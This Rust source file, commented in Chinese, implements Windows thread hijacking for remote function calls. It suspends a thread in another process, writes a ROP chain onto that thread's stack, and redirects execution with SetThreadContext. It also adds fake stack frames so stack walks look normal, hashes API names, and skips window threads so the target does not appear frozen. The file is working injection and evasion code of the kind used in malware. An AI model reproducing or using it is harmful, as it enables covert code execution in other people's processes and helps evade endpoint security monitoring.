//! 线程劫持：借用目标已有线程执行远程函数调用

use crate::gadget::Layout;
use crate::sys;
use std::ffi::c_void;
use std::mem;
use std::time::{Duration, Instant};

/// 线程原始上下文，执行完用它恢复
pub type SavedContext = sys::Context64;

pub fn thread_ids(pid: u32) -> Vec<u32> {
    let mut threads = Vec::new();
    let snapshot = unsafe { crate::dynapi::create_toolhelp32_snapshot()(sys::TH32CS_SNAPTHREAD, 0) };
    if snapshot.is_null() || snapshot as isize == -1 {
        return threads;
    }
    let mut entry: sys::ThreadEntry32 = unsafe { mem::zeroed() };
    entry.dw_size = mem::size_of::<sys::ThreadEntry32>() as u32;
    if unsafe { crate::dynapi::thread32_first()(snapshot, &mut entry) } != 0 {
        loop {
            if entry.th32_owner_process_id == pid {
                threads.push(entry.th32_thread_id);
            }
            if unsafe { crate::dynapi::thread32_next()(snapshot, &mut entry) } == 0 {
                break;
            }
        }
    }
    unsafe {
        let _ = crate::dynapi::close_handle()(snapshot);
    }
    threads
}

fn get_context(h_thread: *mut c_void) -> Option<sys::Context64> {
    let mut ctx: sys::Context64 = unsafe { mem::zeroed() };
    ctx.context_flags = sys::CONTEXT_CONTROL | sys::CONTEXT_INTEGER;
    let ok = unsafe { crate::dynapi::get_thread_context()(h_thread, &mut ctx as *mut _ as *mut c_void) };
    if ok == 0 {
        None
    } else {
        Some(ctx)
    }
}

fn set_context(h_thread: *mut c_void, ctx: &sys::Context64) {
    unsafe {
        crate::dynapi::set_thread_context()(h_thread, ctx as *const _ as *const c_void);
    }
}

/// 恢复线程原上下文
pub fn restore(h_thread: *mut c_void, original: &SavedContext) -> bool {
    if unsafe { crate::dynapi::suspend_thread()(h_thread) } == u32::MAX {
        return false;
    }
    let mut ctx = *original;
    ctx.context_flags = sys::CONTEXT_CONTROL | sys::CONTEXT_INTEGER;
    set_context(h_thread, &ctx);
    unsafe { crate::dynapi::resume_thread()(h_thread) != u32::MAX }
}

/// 在借来的线程栈上伪造 ROP 栈并放行，返回原始上下文。
///
/// 栈布局（S = 伪造栈顶，16 字节对齐）：
///
///   RIP = 裸 ret（弹出 S+0 进 RIP，等价于跳到 S+0）
///   S+0 ..            pop rcx/rdx/r8/r9 依次加载四个参数
///   ...               function
///   ...               pop rcx（吃掉伪造帧） frame1
///   ...               pop rcx（吃掉伪造帧） frame2
///   ...               park（函数返回后停在这里）
///   ...               shadow space
pub fn hijack(
    h_process: *mut c_void,
    h_thread: *mut c_void,
    layout: &Layout,
    args: [u64; 4],
    function: u64,
) -> Option<SavedContext> {
    if unsafe { crate::dynapi::suspend_thread()(h_thread) } == u32::MAX {
        trace_line!(&format!(
            "hijack: SuspendThread 失败 err={}",
            std::io::Error::last_os_error()
        ));
        return None;
    }
    let original = match get_context(h_thread) {
        Some(ctx) => ctx,
        None => {
            trace_line!("hijack: GetThreadContext 失败");
            unsafe { crate::dynapi::resume_thread()(h_thread) };
            return None;
        }
    };

    let mut body: Vec<u64> = Vec::new();
    for (gadget, value) in [
        (layout.pops.rcx, args[0]),
        (layout.pops.rdx, args[1]),
        (layout.pops.r8, args[2]),
        (layout.pops.r9, args[3]),
    ] {
        body.push(gadget.address as u64);
        body.push(value);
        body.extend(std::iter::repeat(0u64).take(gadget.extra));
    }

    let function_index = body.len();
    body.push(function);
    // function 的返回地址：park。它永远不会返回，一直自旋
    body.push(layout.park as u64);
    // x64 影子空间
    body.extend_from_slice(&[0u64; 4]);
    // 伪造帧放在 park 和影子空间之后。
    // park 是 `jmp $`，执行流到不了这里，它们只作为数据留在栈上：
    // 栈回溯从当前 RSP 往上走时，会依次看到 park → shadow → frame1 → frame2，
    // 与真实调用栈的形状一致。
    for i in 0..layout.frame_count {
        body.push(layout.frames[i]);
    }

    // 对齐推导：
    //   初始 RIP=ret, RSP=S。每次 ret 把 stack[k] 弹入 RIP，RSP 变成 S+8(k+1)。
    //   所以执行到 stack[idx] 时 RSP = S + 8*(idx+1)。
    //   函数入口要求 RSP % 16 == 8（S 16 对齐），即 (idx+1) 为奇数，**idx 必须是偶数**。
    //
    // 补 ret 会让 function 的实际下标 +1，所以要按补齐后的下标判断：
    //   function_index 为奇数时必须补一个，补完变成偶数。
    let mut stack: Vec<u64> = Vec::new();
    if function_index % 2 != 0 {
        stack.push(layout.ret as u64);
    }
    stack.extend_from_slice(&body);

    let fake_stack = ((original.rsp as usize) - 0x100) & !0xF;
    let mut written = 0usize;
    let ok = unsafe {
        crate::dynapi::write_process_memory()(
            h_process,
            fake_stack as *mut c_void,
            stack.as_ptr() as *const c_void,
            stack.len() * mem::size_of::<u64>(),
            &mut written,
        )
    };

    trace_line!(&format!(
        "hijack: orig.rip=0x{:X} orig.rsp=0x{:X} fake=0x{:X} written={} ok={}",
        original.rip, original.rsp, fake_stack, written, ok
    ));
    trace_line!(&format!(
        "  ret=0x{:X} park=0x{:X} func=0x{:X} fn_slot={} slots={} pad={}",
        layout.ret,
        layout.park,
        function,
        function_index,
        stack.len(),
        stack.len() - body.len()
    ));
    trace_line!(&format!(
        "  pops: rcx=0x{:X}(+{}) rdx=0x{:X}(+{}) r8=0x{:X}(+{}) r9=0x{:X}(+{})",
        layout.pops.rcx.address,
        layout.pops.rcx.extra,
        layout.pops.rdx.address,
        layout.pops.rdx.extra,
        layout.pops.r8.address,
        layout.pops.r8.extra,
        layout.pops.r9.address,
        layout.pops.r9.extra
    ));
    trace_line!(&{
        let mut dump = String::from("  stack:");
        for (i, v) in stack.iter().enumerate() {
            if i % 3 == 0 {
                dump.push_str(&format!("\n    [{:2}]", i));
            }
            dump.push_str(&format!(" 0x{:X}", v));
        }
        dump
    });

    if ok == 0 {
        trace_line!(&format!(
            "hijack: WriteProcessMemory 失败 err={}",
            std::io::Error::last_os_error()
        ));
        unsafe { crate::dynapi::resume_thread()(h_thread) };
        return None;
    }

    let mut ctx = original;
    ctx.rsp = fake_stack as u64;
    ctx.rip = layout.ret as u64;
    ctx.context_flags = sys::CONTEXT_CONTROL | sys::CONTEXT_INTEGER;
    set_context(h_thread, &ctx);

    // 读回确认 SetThreadContext 真的写进去了
    if let Some(_check) = get_context(h_thread) {
        trace_line!(&format!(
            "  setctx readback: rip=0x{:X} rsp=0x{:X} (want ret=0x{:X} fake=0x{:X})",
            _check.rip, _check.rsp, layout.ret, fake_stack
        ));
    }

    unsafe {
        crate::dynapi::resume_thread()(h_thread);
    }
    Some(original)
}


/// 给消息循环线程发 WM_NULL，让它从等待中返回用户态。
/// 用于「只放行不等待」的场景：SetThreadContext 改了 RIP/RSP，
/// 但线程阻塞在内核等待里时不会立刻生效，必须先叫醒。
/// 返回是否成功投递（0 表示线程没有消息队列）。
pub fn wake(h_thread: *mut c_void) -> bool {
    let tid = unsafe { crate::dynapi::get_thread_id()(h_thread) };
    unsafe { crate::dynapi::post_thread_message_w()(tid, sys::WM_NULL, 0, 0) != 0 }
}
/// 轮询等线程停在 park；对消息循环线程发 WM_NULL 唤醒。
///
/// 关键：GetThreadContext 必须先 SuspendThread 再读，否则拿到的是撕裂的上下文。
/// MSVC 下不挂起通常也能过，但 GNU 版时序更紧，会在写入中途读到半更新状态，
/// 表现为偶发的「写入第 N 字节超时」。
pub fn wait_park(h_thread: *mut c_void, park: usize, timeout: Duration) -> Option<sys::Context64> {
    let tid = unsafe { crate::dynapi::get_thread_id()(h_thread) };
    let start = Instant::now();
    let mut posted = false;
    let mut samples = 0;
    let mut rounds = 0u32;

    loop {
        if unsafe { crate::dynapi::post_thread_message_w()(tid, sys::WM_NULL, 0, 0) } != 0 {
            if !posted {
                trace_line!(&format!("  post ok: tid={}", tid));
            }
            posted = true;
        } else if !posted {
            trace_line!(&format!(
                "  post FAIL: tid={} err={}",
                tid,
                std::io::Error::last_os_error()
            ));
        }

        // 先挂起再读上下文，读完立刻恢复，保证读到一致的快照
        let snapshot = unsafe {
            if crate::dynapi::suspend_thread()(h_thread) == u32::MAX {
                None
            } else {
                let ctx = get_context(h_thread);
                crate::dynapi::resume_thread()(h_thread);
                ctx
            }
        };

        if let Some(ctx) = snapshot {
            if samples < 6 {
                log!("[park] rip=0x{:X} rax=0x{:X}", ctx.rip, ctx.rax);
                samples += 1;
            }
            if ctx.rip == park as u64 {
                trace_line!(&format!(
                    "  wait_park: 命中 tid={} 轮数={} 耗时={}ms",
                    tid, rounds, start.elapsed().as_millis()
                ));
                return Some(ctx);
            }
        }

        rounds += 1;
        if start.elapsed() >= timeout {
            trace_line!(&format!(
                "  wait_park: 超时 tid={} 轮数={} 耗时={}ms posted={}",
                tid, rounds, start.elapsed().as_millis(), posted
            ));
            return None;
        }
        // 线程没有消息队列时 PostThreadMessageW 返回 0，无法靠 WM_NULL 唤醒。
        // 但它可能本来就在用户态运行，给足时间让它自己跑到 park，
        // 不要过早放弃（之前 200ms 就退出，GNU 版经常来不及）。
        if !posted && start.elapsed() >= Duration::from_millis(800) {
            trace_line!(&format!(
                "  wait_park: 无消息队列提前退出 tid={} 轮数={} 耗时={}ms",
                tid, rounds, start.elapsed().as_millis()
            ));
            return None;
        }
        std::thread::sleep(Duration::from_millis(5));
    }
}

/// 一次完整远程调用，返回 RAX
pub fn call(
    h_process: *mut c_void,
    h_thread: *mut c_void,
    layout: &Layout,
    args: [u64; 4],
    function: u64,
) -> Option<u64> {
    call_timeout(h_process, h_thread, layout, args, function, Duration::from_millis(3000))
}

/// 带超时的远程调用
pub fn call_timeout(
    h_process: *mut c_void,
    h_thread: *mut c_void,
    layout: &Layout,
    args: [u64; 4],
    function: u64,
    timeout: Duration,
) -> Option<u64> {
    let original = hijack(h_process, h_thread, layout, args, function)?;
    // 放行后线程要先把 SetThreadContext 的上下文装进 CPU 寄存器才会执行，
    // 立刻 Suspend 有概率抢在生效前挂起，导致读到旧上下文。
    // 先让线程跑一小会儿再开始轮询。
    std::thread::sleep(Duration::from_millis(1));
    let parked = wait_park(h_thread, layout.park, timeout);
    restore(h_thread, &original);
    parked.map(|ctx| ctx.rax)
}

/// 找一个可立即劫持的线程。
///
/// `avoid` 是持有目标顶层窗口的线程。劫持它们会让窗口失去消息泵
/// （任务管理器显示「无响应」），所以优先跳过，实在没别的再兜底。
///
/// probe 函数必须用**目标进程里真实存在的函数地址**：
/// MSVC 下 `GetCurrentThreadId as usize` 是 kernel32 的真实地址，
/// 但 GNU（mingw import library）下拿到的是本程序 IAT 里的 thunk，
/// 把它写进目标进程的 RIP 会立即崩溃。所以统一走 GetProcAddress 解析。
pub fn find_thread(
    h_process: *mut c_void,
    pid: u32,
    layout: &Layout,
    avoid: &[u32],
) -> Option<*mut c_void> {
    let probe = probe_function(&layout.pops)?;
    let threads = thread_ids(pid);
    // 非窗口线程优先，窗口线程兜底
    let mut candidates: Vec<u32> = threads.iter().copied().filter(|t| !avoid.contains(t)).collect();
    candidates.extend(threads.iter().copied().filter(|t| avoid.contains(t)));
    for tid in candidates {
        let h_thread = unsafe { crate::dynapi::open_thread()(sys::THREAD_RIGHTS, 0, tid) };
        if h_thread.is_null() || h_thread as isize == -1 {
            continue;
        }
        if call_timeout(
            h_process,
            h_thread,
            layout,
            [0; 4],
            probe,
            Duration::from_millis(1500),
        )
        .is_some()
        {
            return Some(h_thread);
        }
        unsafe {
            let _ = crate::dynapi::close_handle()(h_thread);
        }
    }
    None
}

/// 解析一个真实存在、无副作用的探测函数地址（GetCurrentThreadId）。
fn probe_function(pops: &crate::gadget::Pops) -> Option<u64> {
    let _ = pops;
    crate::api::resolve(mh!("kernel32.dll"), fh!("GetCurrentThreadId")).map(|a| a as u64)
}
